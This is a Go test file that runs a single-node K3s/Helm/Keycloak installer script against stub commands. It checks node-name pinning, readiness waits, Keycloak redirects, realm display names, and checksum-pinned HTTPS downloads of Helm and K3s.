package deploy_test

// Tests of the single-node installer fixes of milestone v0.1.0 (#155):
// node readiness and the pinned node name (#165), the Keycloak root on the
// front (#166), the realm display name (#167) and the removal of K3s and
// Helm that installers before markers put there (#168). The installer's
// functions run from the sourced script against stub commands, so nothing
// on the host or in a cluster changes (NFR-OPS-01, NFR-OPS-02).

import (
	"encoding/base64"
	"encoding/json"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"runtime"
	"strings"
	"testing"

	"go.yaml.in/yaml/v3"
)

// Stubs for the sourced installer. kubectl answers from STUB_* variables:
// STUB_API (up/down), STUB_NODES (node names), STUB_CP_NODES (nodes of the
// control plane pods), STUB_READY (Ready condition of "get node X"),
// STUB_NODE_AFTER (how many "get node X" calls fail before the node is
// registered). STUB_LB=1 reports a LoadBalancer on port 80, which stops
// install_front right after it wrote the front's routes.
var installStubs = map[string]string{
	"kubectl": `#!/bin/sh
echo "kubectl $*" >> "$STUB_LOG"
case "$*" in
  "get --raw /readyz") [ "${STUB_API:-up}" = up ] ;;
  "get nodes -o name") for n in $STUB_NODES; do echo "node/$n"; done ;;
  "get nodes --no-headers") for n in $STUB_NODES; do echo "$n NotReady <none> 1d v1.31.5+k3s1"; done ;;
  "-n zeroray-controlplane get pods -o jsonpath="*) for n in $STUB_CP_NODES; do echo "$n"; done ;;
  "get node "*" -o jsonpath="*) echo "${STUB_READY:-True}" ;;
  "get node "*)
    n=$(cat "$STUB_DIR/node-calls" 2>/dev/null || echo 0); n=$((n + 1)); echo "$n" > "$STUB_DIR/node-calls"
    [ "$n" -gt "${STUB_NODE_AFTER:-0}" ] ;;
  "wait --for=condition=Ready node/"*) exit 0 ;;
  *"get secret"*) echo eA== ;;
  "get services -A -o json")
    if [ "${STUB_LB:-}" = 1 ]; then
      echo '{"items":[{"metadata":{"namespace":"x","name":"lb"},"spec":{"type":"LoadBalancer","ports":[{"port":80}]}}]}'
    else echo '{"items":[]}'; fi ;;
  *) exit 0 ;;
esac
`,
	"hostname":  "#!/bin/sh\necho \"${STUB_HOSTNAME:-Demo-1.c.example.internal}\"\n",
	"sleep":     "#!/bin/sh\nexit 0\n",
	"systemctl": "#!/bin/sh\necho \"systemctl $*\" >> \"$STUB_LOG\"\nexit 0\n",
}

type sourcedRun struct {
	out, calls string
	err        error
}

// runSourced sources install.sh and runs the bash snippet with the stubs
// first on PATH; k3s adds a k3s stub (an installed K3s) printing that
// version. $K3S_DIR and $STATE_DIR point into the test directory.
func runSourced(t *testing.T, k3s string, snippet string, env ...string) (sourcedRun, string) {
	t.Helper()
	if runtime.GOOS == "windows" {
		t.Skip("the installer runs on Linux")
	}
	if _, err := exec.LookPath("bash"); err != nil {
		t.Skip("bash not found")
	}
	dir := t.TempDir()
	bin := filepath.Join(dir, "bin")
	for _, d := range []string{bin, filepath.Join(dir, "k3s", "config.yaml.d"), filepath.Join(dir, "state")} {
		if err := os.MkdirAll(d, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	stubs := map[string]string{}
	for k, v := range installStubs {
		stubs[k] = v
	}
	if k3s != "" {
		stubs["k3s"] = "#!/bin/sh\necho \"k3s $*\" >> \"$STUB_LOG\"\n[ \"$1\" = --version ] && echo \"k3s version " + k3s + " (0000000)\"\nexit 0\n"
	}
	for name, body := range stubs {
		if err := os.WriteFile(filepath.Join(bin, name), []byte(body), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	stubLog := filepath.Join(dir, "calls.log")
	prelude := `source "$SCRIPT"
K3S_DIR=$TEST_DIR/k3s
K3S_DROPIN=$K3S_DIR/config.yaml.d/50-zeroray.yaml
K3S_NODE_DROPIN=$K3S_DIR/config.yaml.d/40-zeroray-node-name.yaml
STATE_DIR=$TEST_DIR/state
`
	cmd := exec.Command("bash", "-c", prelude+snippet)
	cmd.Env = append([]string{
		"PATH=" + bin + ":/usr/local/bin:/usr/bin:/bin",
		"HOME=" + dir,
		"SCRIPT=" + filepath.Join(repoRoot(t), "deploy/single-node/install.sh"),
		"TEST_DIR=" + dir,
		"STUB_DIR=" + dir,
		"STUB_LOG=" + stubLog,
	}, env...)
	out, err := cmd.CombinedOutput()
	t.Logf("%s\n%v\n%s", snippet, err, out)
	calls, _ := os.ReadFile(stubLog)
	return sourcedRun{out: string(out), calls: string(calls), err: err}, dir
}

const pinSnippet = `pin_node_name && rc=0 || rc=$?
echo "rc=$rc node=$NODE_NAME"
cat "$K3S_NODE_DROPIN" 2>/dev/null || echo "no drop-in"
`

// TestSingleNodePinsNodeName_NFR_OPS_01 (#165): the installer pins the K3s
// node name in a drop-in, so a restart keeps the node the pods are bound
// to even when the host name changes (cloud VMs, Spot preemption).
func TestSingleNodePinsNodeName_NFR_OPS_01(t *testing.T) {
	t.Run("new K3s takes the host name, lowercased", func(t *testing.T) {
		r, _ := runSourced(t, "", pinSnippet)
		want := []string{"rc=0 node=demo-1.c.example.internal", `node-name: "demo-1.c.example.internal"`}
		for _, w := range want {
			if !strings.Contains(r.out, w) {
				t.Errorf("output lacks %q\n%s", w, r.out)
			}
		}
	})
	t.Run("existing K3s keeps its node name without a restart", func(t *testing.T) {
		r, _ := runSourced(t, "v1.31.5+k3s1", pinSnippet, "STUB_NODES=vm-a.example.internal", "STUB_HOSTNAME=vm-a")
		for _, w := range []string{"rc=0 node=vm-a.example.internal", `node-name: "vm-a.example.internal"`} {
			if !strings.Contains(r.out, w) {
				t.Errorf("output lacks %q\n%s", w, r.out)
			}
		}
	})
	t.Run("second node after a host name change: the installation's node, restart", func(t *testing.T) {
		r, _ := runSourced(t, "v1.31.5+k3s1", pinSnippet, "STUB_NODES=vm-a.example.internal vm-a",
			"STUB_CP_NODES=vm-a.example.internal vm-a.example.internal", "STUB_READY=Unknown", "STUB_HOSTNAME=vm-a")
		for _, w := range []string{"several nodes; the installation runs on vm-a.example.internal", "rc=1 node=vm-a.example.internal",
			`node-name: "vm-a.example.internal"`} {
			if !strings.Contains(r.out, w) {
				t.Errorf("output lacks %q\n%s", w, r.out)
			}
		}
	})
	t.Run("several nodes and no clear owner: refused", func(t *testing.T) {
		r, _ := runSourced(t, "v1.31.5+k3s1", pinSnippet, "STUB_NODES=a b", "STUB_CP_NODES=a b")
		if r.err == nil || !strings.Contains(r.out, "set NODE_NAME to this host's node") {
			t.Errorf("ambiguous nodes accepted\n%s", r.out)
		}
	})
	t.Run("rerun reads the pinned name and changes nothing", func(t *testing.T) {
		r, _ := runSourced(t, "", `printf '# x\nnode-name: "pinned.example"\n' > "$K3S_NODE_DROPIN"
`+pinSnippet+`printf 'node-name: "pinned.example"\n' | cmp -s - <(tail -n1 "$K3S_NODE_DROPIN") && echo same-name`)
		if !strings.Contains(r.out, "node=pinned.example") || !strings.Contains(r.out, "same-name") {
			t.Errorf("pinned name not kept\n%s", r.out)
		}
	})
	t.Run("the user's own node-name wins", func(t *testing.T) {
		r, _ := runSourced(t, "v1.31.5+k3s1", `printf 'node-name: mine\n' > "$K3S_DIR/config.yaml"
`+pinSnippet, "STUB_NODES=mine")
		if !strings.Contains(r.out, "rc=0 node=mine") || !strings.Contains(r.out, "no drop-in") {
			t.Errorf("drop-in written although the K3s configuration sets node-name\n%s", r.out)
		}
	})
	t.Run("the user's node-name before K3s is installed", func(t *testing.T) {
		r, _ := runSourced(t, "", `printf 'node-name: "early-name" # mine\n' > "$K3S_DIR/config.yaml"
`+pinSnippet)
		if !strings.Contains(r.out, "rc=0 node=early-name") || !strings.Contains(r.out, "no drop-in") {
			t.Errorf("node-name of the K3s configuration not read\n%s", r.out)
		}
	})
	t.Run("invalid NODE_NAME refused", func(t *testing.T) {
		r, _ := runSourced(t, "", pinSnippet, "NODE_NAME=Bad_Name")
		if r.err == nil || !strings.Contains(r.out, "is not a lowercase DNS name") {
			t.Errorf("invalid NODE_NAME accepted\n%s", r.out)
		}
	})
}

// TestSingleNodeWaitsForNode_NFR_OPS_01 (#165): right after K3s starts the
// node list is empty; the installer waits until its node is registered and
// then for Ready, instead of a "kubectl wait --all" that fails at once.
func TestSingleNodeWaitsForNode_NFR_OPS_01(t *testing.T) {
	r, _ := runSourced(t, "v1.31.5+k3s1", `NODE_NAME=vm-a; wait_node_ready && echo waited`, "STUB_NODE_AFTER=3")
	if r.err != nil || !strings.Contains(r.out, "waited") {
		t.Fatalf("wait_node_ready failed\n%s", r.out)
	}
	if n := strings.Count(r.calls, "kubectl get node vm-a\n"); n != 4 {
		t.Errorf("node polled %d times, want 4 (3 misses, then registered)\n%s", n, r.calls)
	}
	if !strings.Contains(r.calls, "kubectl wait --for=condition=Ready node/vm-a") {
		t.Errorf("no Ready wait on the node\n%s", r.calls)
	}
	raw, err := os.ReadFile(filepath.Join(repoRoot(t), "deploy/single-node/install.sh"))
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(raw), "nodes --all") {
		t.Error("install.sh still waits with kubectl wait nodes --all, which fails on an empty node list")
	}
}

// TestSingleNodeKeycloakRoot_FR_IDN_01 (#166): the front sends the root of
// keycloak.<domain> to the realm's account page on the public host, not to
// Keycloak's admin console redirect (http://localhost:8080/admin/).
func TestSingleNodeKeycloakRoot_FR_IDN_01(t *testing.T) {
	r, dir := runSourced(t, "v1.31.5+k3s1", `DOMAIN=demo.example.com
KEYCLOAK_URL=https://keycloak.$DOMAIN OIDC_ISSUER=https://keycloak.$DOMAIN/realms/$REALM ADMIN_HOST=admin.$DOMAIN
KEYCLOAK_ACCOUNT_URL=$OIDC_ISSUER/account/
install_front`, "STUB_LB=1")
	if !strings.Contains(r.out, "LoadBalancer Services already use ports") {
		t.Fatalf("install_front did not stop where the test expects\n%s", r.out)
	}
	raw, err := os.ReadFile(filepath.Join(dir, "state", "front-dynamic.yaml"))
	if err != nil {
		t.Fatal(err)
	}
	var cfg struct {
		HTTP struct {
			Routers map[string]struct {
				Rule        string   `yaml:"rule"`
				Priority    int      `yaml:"priority"`
				Service     string   `yaml:"service"`
				Middlewares []string `yaml:"middlewares"`
			} `yaml:"routers"`
			Middlewares map[string]struct {
				RedirectRegex struct {
					Regex       string `yaml:"regex"`
					Replacement string `yaml:"replacement"`
				} `yaml:"redirectRegex"`
			} `yaml:"middlewares"`
		} `yaml:"http"`
	}
	if err := yaml.Unmarshal(raw, &cfg); err != nil {
		t.Fatalf("front routes: %v\n%s", err, raw)
	}
	root, ok := cfg.HTTP.Routers["keycloak-root"]
	if !ok {
		t.Fatalf("no keycloak-root router\n%s", raw)
	}
	if root.Rule != "Host(`keycloak.demo.example.com`) && Path(`/`)" || root.Service != "keycloak" ||
		len(root.Middlewares) != 1 || root.Middlewares[0] != "keycloak-root" {
		t.Errorf("keycloak-root router = %+v", root)
	}
	if kc := cfg.HTTP.Routers["keycloak"]; root.Priority <= len(kc.Rule) {
		t.Errorf("keycloak-root priority %d does not beat the keycloak router (rule length %d)", root.Priority, len(kc.Rule))
	}
	if !strings.Contains(cfg.HTTP.Routers["keycloak"].Rule, "!PathPrefix(`/admin`)") {
		t.Error("the admin console is no longer kept off the public host")
	}
	mw := cfg.HTTP.Middlewares["keycloak-root"].RedirectRegex
	if mw.Replacement != "https://keycloak.demo.example.com/realms/zeroray-dev/account/" {
		t.Errorf("root redirect goes to %q", mw.Replacement)
	}
	// Traefik matches redirectRegex with Go's regexp against the full URL.
	re, err := regexp.Compile(mw.Regex)
	if err != nil {
		t.Fatalf("redirect regex %q: %v", mw.Regex, err)
	}
	for url, want := range map[string]bool{
		"https://keycloak.demo.example.com/":                      true,
		"https://keycloak.demo.example.com":                       true,
		"https://keycloak.demo.example.com/?x=1":                  true,
		"https://keycloak.demo.example.com/realms/zeroray-dev/":   false,
		"https://keycloak.demo.example.com/resources/x?y=http://": false,
	} {
		if re.MatchString(url) != want {
			t.Errorf("redirect regex on %s = %v, want %v", url, !want, want)
		}
	}
	if strings.Contains(string(raw), "localhost") {
		t.Errorf("front routes mention localhost\n%s", raw)
	}
}

// TestSingleNodeRealmDisplayName_FR_IDN_01 (#167): the single-node profile
// shows "ZeroRay" on the login pages; the development and k3d profiles keep
// the test realm's fixture wording; the installer also renames a realm an
// earlier installation imported, and validates its setting.
func TestSingleNodeRealmDisplayName_FR_IDN_01(t *testing.T) {
	root := repoRoot(t)
	realm := func(t *testing.T, extra ...string) map[string]any {
		t.Helper()
		args := append([]string{"--set", "baseDomain=demo.example.com",
			"--set-file", "keycloak.bundled.realmTemplate=" + filepath.Join(root, "test/fixtures/keycloak/realm-zeroray-dev.json.tmpl")}, extra...)
		objs, err := render(t, args...)
		if err != nil {
			t.Fatalf("helm template: %v", err)
		}
		kc := find(t, objs, "Secret", idpNS, "zeroray-keycloak")
		b, err := base64.StdEncoding.DecodeString(str(kc, "data", "zeroray-dev-realm.json"))
		if err != nil {
			t.Fatal(err)
		}
		var r map[string]any
		if err := json.Unmarshal(b, &r); err != nil {
			t.Fatal(err)
		}
		return r
	}
	if got := realm(t, "-f", filepath.Join(root, "deploy/helm/zeroray/values-single-node.yaml"))["displayName"]; got != "ZeroRay" {
		t.Errorf("single-node realm displayName = %v, want ZeroRay", got)
	}
	if got := fmtAny(realm(t, "-f", filepath.Join(root, "deploy/helm/zeroray/values-k3d.yaml"))["displayName"]); !strings.Contains(got, "fixture") {
		t.Errorf("k3d realm displayName = %q, want the fixture wording", got)
	}
	r := realm(t, "-f", filepath.Join(root, "deploy/helm/zeroray/values-single-node.yaml"), "--set-string", "keycloak.bundled.realmDisplayName=Acme Access")
	if r["displayName"] != "Acme Access" || r["displayNameHtml"] != nil {
		t.Errorf("realmDisplayName override: displayName = %v, displayNameHtml = %v", r["displayName"], r["displayNameHtml"])
	}
	script, err := os.ReadFile(filepath.Join(root, "deploy/single-node/install.sh"))
	if err != nil {
		t.Fatal(err)
	}
	for _, want := range []string{`--set-string "keycloak.bundled.realmDisplayName=$REALM_DISPLAY_NAME"`,
		`DISPLAY_NAME="$REALM_DISPLAY_NAME"`, `k update "realms/$REALM" -s "displayName=$DISPLAY_NAME"`,
		// A rerun keeps a name an operator gave the realm in the console
		// unless REALM_DISPLAY_NAME is set; it replaces only the fixture's.
		`REALM_DISPLAY_NAME_SET=${REALM_DISPLAY_NAME:+1}`, `DISPLAY_NAME_SET="$REALM_DISPLAY_NAME_SET"`,
		`[[ -n "$DISPLAY_NAME_SET" || -z "$current" || "$current" == *"fixture data only"* ]]`} {
		if !strings.Contains(string(script), want) {
			t.Errorf("install.sh does not contain %q", want)
		}
	}
	for name, ok := range map[string]bool{"ZeroRay": true, "ZeroRay (demo)": true, "Acme_Access-1.0": true,
		`x"y`: false, "<b>x</b>": false, "a,b": false, " lead": false, strings.Repeat("a", 65): false} {
		r, _ := runSourced(t, "", `valid_display_name "$NAME" && echo valid || echo invalid`, "NAME="+name)
		if got := strings.TrimSpace(r.out) == "valid"; got != ok {
			t.Errorf("REALM_DISPLAY_NAME %q valid = %v, want %v", name, got, ok)
		}
	}
}

func fmtAny(v any) string {
	s, _ := v.(string)
	return s
}

// TestSingleNodeUnmarkedHelm_NFR_OPS_01 (#168): Helm without a marker is a
// removal candidate only when the install state shows an earlier run, the
// first marker-aware run did not record it as found, and its version is the
// one installers before markers pinned; the removal then needs
// UNINSTALL_UNMARKED=1 or a typed confirmation.
func TestSingleNodeUnmarkedHelm_NFR_OPS_01(t *testing.T) {
	const snippet = `HELM_BIN=$TEST_DIR/helm
printf '#!/bin/sh\necho "%s+g3d8990f"\n' "$HELM_VERSION_STUB" > "$HELM_BIN"; chmod 755 "$HELM_BIN"
for f in $STATE_FILES; do : > "$STATE_DIR/$f"; done
unmarked_candidate helm && echo candidate || echo not-candidate
UNINSTALL_UNMARKED=$DECIDE DRY_RUN=1 decide_unmarked "" 1; echo "remove=${REMOVE_UNMARKED:-no}"
`
	for _, c := range []struct {
		name, version, files, decide string
		candidate                    bool
		remove                       string
	}{
		{"rc.2 state, pinned version", "v3.19.0", "join-ca-fingerprint realm.json.tmpl", "", true, "remove=no"},
		{"confirmed by flag", "v3.19.0", ".zeroray-install-state join-ca-fingerprint", "1", true, "remove=1"},
		{"kept by flag", "v3.19.0", "join-ca-fingerprint", "0", true, "remove=no"},
		{"found by the first marker-aware run", "v3.19.0", ".zeroray-install-state found-helm", "", false, ""},
		{"other version", "v3.16.2", "join-ca-fingerprint", "", false, ""},
		{"no earlier run", "v3.19.0", "", "", false, ""},
	} {
		t.Run(c.name, func(t *testing.T) {
			r, _ := runSourced(t, "", snippet, "HELM_VERSION_STUB="+c.version, "STATE_FILES="+c.files, "DECIDE="+c.decide)
			if got := strings.Contains(r.out, "\ncandidate") || strings.HasPrefix(r.out, "candidate"); got != c.candidate {
				t.Errorf("candidate = %v, want %v\n%s", got, c.candidate, r.out)
			}
			if c.remove != "" && !strings.Contains(r.out, c.remove) {
				t.Errorf("output lacks %q\n%s", c.remove, r.out)
			}
		})
	}
}

// TestSingleNodeFoundMarkers_NFR_OPS_01 (#168): the first run of a
// marker-aware installer records K3s and Helm it finds installed as the
// user's (found-k3s, found-helm) as soon as it marks STATE_DIR, before any
// step can fail, so the removal never offers to remove them; a run over an
// earlier installer's state records nothing, because that installer may
// have installed them.
func TestSingleNodeFoundMarkers_NFR_OPS_01(t *testing.T) {
	const snippet = `for f in $STATE_FILES; do : > "$STATE_DIR/$f"; done
printf '#!/bin/sh\necho v3.16.2\n' > "$TEST_DIR/bin/helm"; chmod 755 "$TEST_DIR/bin/helm"
mark_state_dir
for m in found-k3s found-helm; do [[ -e "$STATE_DIR/$m" ]] && echo "has $m" || echo "lacks $m"; done
`
	r, _ := runSourced(t, "v1.31.5+k3s1", snippet, "STATE_FILES=")
	for _, w := range []string{"has found-k3s", "has found-helm"} {
		if !strings.Contains(r.out, w) {
			t.Errorf("first run on existing K3s and Helm: output lacks %q\n%s", w, r.out)
		}
	}
	r, _ = runSourced(t, "v1.31.5+k3s1", snippet, "STATE_FILES=join-ca-fingerprint realm.json.tmpl")
	for _, w := range []string{"lacks found-k3s", "lacks found-helm"} {
		if !strings.Contains(r.out, w) {
			t.Errorf("run over an earlier installer's state: output lacks %q\n%s", w, r.out)
		}
	}
}

// TestSingleNodeUninstallKeepsNodePin_NFR_OPS_01 (#165, #168): the removal
// deletes the node-name drop-in, except when K3s stays and its node is not
// the host name: the K3s restart of the same removal would otherwise
// register a new node and leave the workloads on a NotReady one.
func TestSingleNodeUninstallKeepsNodePin_NFR_OPS_01(t *testing.T) {
	const snippet = `printf 'node-name: "%s"\n' "$PIN" > "$K3S_NODE_DROPIN"
DRY_RUN=1 DELETE_DATA="" REMOVING_K3S=$REMOVING uninstall_host 2>&1 | grep 40-zeroray-node-name
`
	for name, c := range map[string]struct {
		pin, removing, k3s, want string
	}{
		"pin differs, K3s stays":   {"vm-a.example.internal", "", "v1.31.5+k3s1", "kept "},
		"pin is the host name":     {"demo-1.c.example.internal", "", "v1.31.5+k3s1", "would remove "},
		"pin differs, K3s removed": {"vm-a.example.internal", "1", "v1.31.5+k3s1", "would remove "},
		"no K3s left":              {"vm-a.example.internal", "", "", "would remove "},
	} {
		t.Run(name, func(t *testing.T) {
			r, _ := runSourced(t, c.k3s, snippet, "PIN="+c.pin, "REMOVING="+c.removing)
			if !strings.Contains(r.out, c.want) {
				t.Errorf("output lacks %q\n%s", c.want, r.out)
			}
		})
	}
}

// privateHelmPrelude points the installer's Helm paths into the test
// directory and puts an operator's Helm v2 on the PATH and at the path where
// installers up to v0.1.0 put theirs ($HELM_BIN).
const privateHelmPrelude = `HELM_DIR=$TEST_DIR/lib/zeroray
HELM=$HELM_DIR/helm
HELM_BIN=$TEST_DIR/usr-local-bin/helm
mkdir -p "$TEST_DIR/usr-local-bin"
printf '#!/bin/sh\necho v2.17.0+ga690bad\n' > "$HELM_BIN"; chmod 755 "$HELM_BIN"
cp "$HELM_BIN" "$TEST_DIR/bin/helm"
operator_untouched() {
  grep -q v2.17.0 "$HELM_BIN" && grep -q v2.17.0 "$TEST_DIR/bin/helm" && echo "operator helm untouched" || echo "operator helm CHANGED"
}
`

// TestSingleNodePrivateHelm_NFR_OPS_01 (#175): the installer puts its pinned
// Helm in a directory of its own and calls it by path; a Helm of the
// operator's (here v2, on the PATH and in /usr/local/bin) is neither used,
// replaced nor marked as the installer's.
func TestSingleNodePrivateHelm_NFR_OPS_01(t *testing.T) {
	t.Run("from the bundle", func(t *testing.T) {
		r, _ := runSourced(t, "", privateHelmPrelude+`BUNDLE=1
HERE=$TEST_DIR/bundle
mkdir -p "$HERE/bin"
printf '#!/bin/sh\necho v3.19.0+g3d8990f\n' > "$HERE/bin/helm"; chmod 755 "$HERE/bin/helm"
install_helm
cmp -s "$HERE/bin/helm" "$HELM" && echo "private helm from bundle"
"$HELM" version --short
operator_untouched
[[ -e "$STATE_DIR/$MARK_HELM" ]] && echo "marker written" || echo "no marker"
install_helm && echo "second run ok"
`)
		for _, w := range []string{"private helm from bundle", "v3.19.0+g3d8990f", "operator helm untouched", "no marker", "second run ok"} {
			if !strings.Contains(r.out, w) {
				t.Errorf("output lacks %q\n%s", w, r.out)
			}
		}
	})
	t.Run("downloaded, checksum verified, once", func(t *testing.T) {
		for _, tool := range []string{"sha256sum", "tar"} {
			if _, err := exec.LookPath(tool); err != nil {
				t.Skip(tool + " not found")
			}
		}
		// curl serves the files from $TEST_DIR/dl and logs each download.
		r, _ := runSourced(t, "", privateHelmPrelude+`BUNDLE=""
arch=amd64; [[ "$(uname -m)" == aarch64 ]] && arch=arm64
f=helm-$HELM_VERSION-linux-$arch.tar.gz
mkdir -p "$TEST_DIR/dl/linux-$arch"
printf '#!/bin/sh\necho %s+gpinned\n' "$HELM_VERSION" > "$TEST_DIR/dl/linux-$arch/helm"; chmod 755 "$TEST_DIR/dl/linux-$arch/helm"
tar -czf "$TEST_DIR/dl/$f" -C "$TEST_DIR/dl" "linux-$arch/helm"
printf -v "HELM_SHA256_$arch" '%s' "$(sha256sum < "$TEST_DIR/dl/$f" | cut -d' ' -f1)"
`+curlServeStub+`
install_helm
"$HELM" version --short
operator_untouched
echo "state: $(ls "$STATE_DIR" | tr '\n' ' ')"
install_helm && echo "second run ok"
`)
		for _, w := range []string{"v3.19.0+gpinned", "operator helm untouched", "second run ok"} {
			if !strings.Contains(r.out, w) {
				t.Errorf("output lacks %q\n%s", w, r.out)
			}
		}
		if regexp.MustCompile(`state: \S`).MatchString(r.out) {
			t.Errorf("the download left files in STATE_DIR\n%s", r.out)
		}
		// #186: one download (the archive), checked against the pinned
		// sha256 instead of a .sha256sum from the same server, over HTTPS
		// only (also after redirects) with TLS 1.2 or later.
		if n := strings.Count(r.calls, "curl https://get.helm.sh/"); n != 1 {
			t.Errorf("%d downloads, want 1 (the archive, first run only)\n%s", n, r.calls)
		}
		for _, w := range []string{"--proto =https", "--proto-redir =https", "--tlsv1.2"} {
			if !strings.Contains(r.calls, w) {
				t.Errorf("curl was called without %s\n%s", w, r.calls)
			}
		}
	})
	t.Run("a bad checksum installs nothing", func(t *testing.T) {
		// #186: the server's own .sha256sum matches the bad archive, but
		// only the pinned sha256 counts.
		r, _ := runSourced(t, "", privateHelmPrelude+`BUNDLE=""
arch=amd64; [[ "$(uname -m)" == aarch64 ]] && arch=arm64
f=helm-$HELM_VERSION-linux-$arch.tar.gz
mkdir -p "$TEST_DIR/dl"
echo junk > "$TEST_DIR/dl/$f"
( cd "$TEST_DIR/dl" && sha256sum "$f" > "$f.sha256sum" )
`+curlServeStub+`
( install_helm ) && echo "installed" || echo "refused"
echo "state: $(ls "$STATE_DIR" | tr '\n' ' ')"
[[ -e "$HELM" ]] && echo "private helm present" || echo "no private helm"
operator_untouched
`)
		for _, w := range []string{"checksum mismatch", "does not match its pinned sha256", "refused", "no private helm", "operator helm untouched"} {
			if !strings.Contains(r.out, w) {
				t.Errorf("output lacks %q\n%s", w, r.out)
			}
		}
		if regexp.MustCompile(`state: \S`).MatchString(r.out) {
			t.Errorf("the refused download left files in STATE_DIR\n%s", r.out)
		}
		if strings.Contains(r.calls, ".sha256sum") {
			t.Errorf("the installer fetched the server's checksum file\n%s", r.calls)
		}
	})
	t.Run("the bundle's Helm of another version is refused", func(t *testing.T) {
		// #186 (ADR-0058 decision 14, one tested version): the bundle path
		// checks the version, not only the bytes.
		r, _ := runSourced(t, "", privateHelmPrelude+`BUNDLE=1
HERE=$TEST_DIR/bundle
mkdir -p "$HERE/bin"
printf '#!/bin/sh\necho v3.18.6+gother\n' > "$HERE/bin/helm"; chmod 755 "$HERE/bin/helm"
( install_helm ) && echo "installed" || echo "refused"
[[ -e "$HELM" ]] && echo "private helm present" || echo "no private helm"
operator_untouched
`)
		for _, w := range []string{"the bundle's Helm is v3.18.6+gother, not v3.19.0", "refused", "no private helm", "operator helm untouched"} {
			if !strings.Contains(r.out, w) {
				t.Errorf("output lacks %q\n%s", w, r.out)
			}
		}
	})
	t.Run("the removal uses the installer's Helm, else the bundle's, else the PATH's", func(t *testing.T) {
		r, _ := runSourced(t, "", privateHelmPrelude+`BUNDLE=""
echo "checkout: $(uninstall_helm)"
BUNDLE=1
HERE=$TEST_DIR/bundle
mkdir -p "$HERE/bin"; printf '#!/bin/sh\n' > "$HERE/bin/helm"; chmod 755 "$HERE/bin/helm"
echo "bundle: $(uninstall_helm)"
mkdir -p "$HELM_DIR"; printf '#!/bin/sh\n' > "$HELM"; chmod 755 "$HELM"
echo "private: $(uninstall_helm)"
`)
		for _, re := range []string{`checkout: \S+/bin/helm\n`, `bundle: \S+/bundle/bin/helm\n`, `private: \S+/lib/zeroray/helm\n`} {
			if !regexp.MustCompile(re).MatchString(r.out) {
				t.Errorf("uninstall_helm picked the wrong Helm (want %s)\n%s", re, r.out)
			}
		}
	})
}

// curlServeStub replaces curl with a stub that serves the file named by the
// last path segment of the URL from $TEST_DIR/dl (failing when it is
// missing) and logs the URL and the options.
const curlServeStub = `cat > "$TEST_DIR/bin/curl" <<'SH'
#!/bin/sh
url=; out=; args="$*"
while [ $# -gt 0 ]; do case "$1" in -o|--retry|--max-time|--proto|--proto-redir) [ "$1" = -o ] && out=$2; shift ;; -*) ;; *) url=$1 ;; esac; shift; done
echo "curl $url" >> "$STUB_LOG"
echo "curl-args $args" >> "$STUB_LOG"
f="$TEST_DIR/dl/${url##*/}"
[ -f "$f" ] || exit 22
cp "$f" "$out"
SH
chmod 755 "$TEST_DIR/bin/curl"`

// TestSingleNodePinnedHelm_NFR_OPS_01 (#186): install.sh and build-bundle.sh
// pin the same Helm version and the same sha256 per architecture, and
// neither falls back to a checksum file from get.helm.sh.
func TestSingleNodePinnedHelm_NFR_OPS_01(t *testing.T) {
	root := repoRoot(t)
	pins := map[string]map[string]string{}
	for _, f := range []string{"install.sh", "build-bundle.sh"} {
		b, err := os.ReadFile(filepath.Join(root, "deploy/single-node", f))
		if err != nil {
			t.Fatal(err)
		}
		text := string(b)
		pins[f] = map[string]string{}
		for _, name := range []string{"HELM_VERSION", "HELM_SHA256_amd64", "HELM_SHA256_arm64"} {
			m := regexp.MustCompile(`(?m)^` + name + `=(\S+)$`).FindStringSubmatch(text)
			if m == nil {
				t.Errorf("%s: %s is not pinned", f, name)
				continue
			}
			pins[f][name] = m[1]
			if strings.HasPrefix(name, "HELM_SHA256_") && !regexp.MustCompile(`^[0-9a-f]{64}$`).MatchString(m[1]) {
				t.Errorf("%s: %s=%s is not a sha256", f, name, m[1])
			}
		}
		if strings.Contains(text, "$f.sha256sum") {
			t.Errorf("%s still checks Helm against a checksum file", f)
		}
		for _, line := range strings.Split(text, "\n") {
			if strings.Contains(line, "curl ") && strings.Contains(line, "get.helm.sh") && !strings.Contains(line, "--proto '=https'") {
				t.Errorf("%s: Helm download without --proto '=https': %s", f, strings.TrimSpace(line))
			}
		}
	}
	for name, v := range pins["install.sh"] {
		if pins["build-bundle.sh"][name] != v {
			t.Errorf("%s differs: install.sh %s, build-bundle.sh %s", name, v, pins["build-bundle.sh"][name])
		}
	}
}

// k3sDownloadPrelude serves a fake K3s install script and binary for this
// host's architecture from $TEST_DIR/dl and pins their sums, unless
// NO_PIN is set; the binary goes to $K3S_BINARY.
const k3sDownloadPrelude = `arch=$(host_arch); asset=k3s; [[ "$arch" == arm64 ]] && asset=k3s-arm64
mkdir -p "$TEST_DIR/dl"
printf '#!/bin/sh\necho fake k3s installer\n' > "$TEST_DIR/dl/install.sh"
printf '#!/bin/sh\necho fake k3s\n' > "$TEST_DIR/dl/$asset"
if [[ -z "${NO_PIN:-}" ]]; then
  K3S_INSTALL_SH_SHA256=$(sha256sum < "$TEST_DIR/dl/install.sh" | cut -d' ' -f1)
  printf -v "K3S_SHA256_$arch" '%s' "$(sha256sum < "$TEST_DIR/dl/$asset" | cut -d' ' -f1)"
fi
K3S_BINARY=$TEST_DIR/usr-local-bin/k3s
` + curlServeStub + `
`

// TestSingleNodePinnedK3s_NFR_OPS_01 (#186): the K3s install script and
// binary are downloaded over HTTPS only and checked against pinned sha256
// values before anything runs or is placed; another K3S_VERSION without
// pins is refused before any download.
func TestSingleNodePinnedK3s_NFR_OPS_01(t *testing.T) {
	if _, err := exec.LookPath("sha256sum"); err != nil {
		t.Skip("sha256sum not found")
	}
	t.Run("the pinned release", func(t *testing.T) {
		r, _ := runSourced(t, "", k3sDownloadPrelude+`download_k3s && echo "downloaded"
"$K3S_BINARY"
[[ -f "$STATE_DIR/k3s-install.sh" ]] && echo "install script kept for the installer"
[[ -e "$STATE_DIR/k3s.download" ]] && echo "download left behind" || echo "no leftovers"
`)
		for _, w := range []string{"downloaded", "fake k3s", "install script kept for the installer", "no leftovers"} {
			if !strings.Contains(r.out, w) {
				t.Errorf("output lacks %q\n%s", w, r.out)
			}
		}
		for _, w := range []string{"curl https://raw.githubusercontent.com/k3s-io/k3s/v1.31.5%2Bk3s1/install.sh",
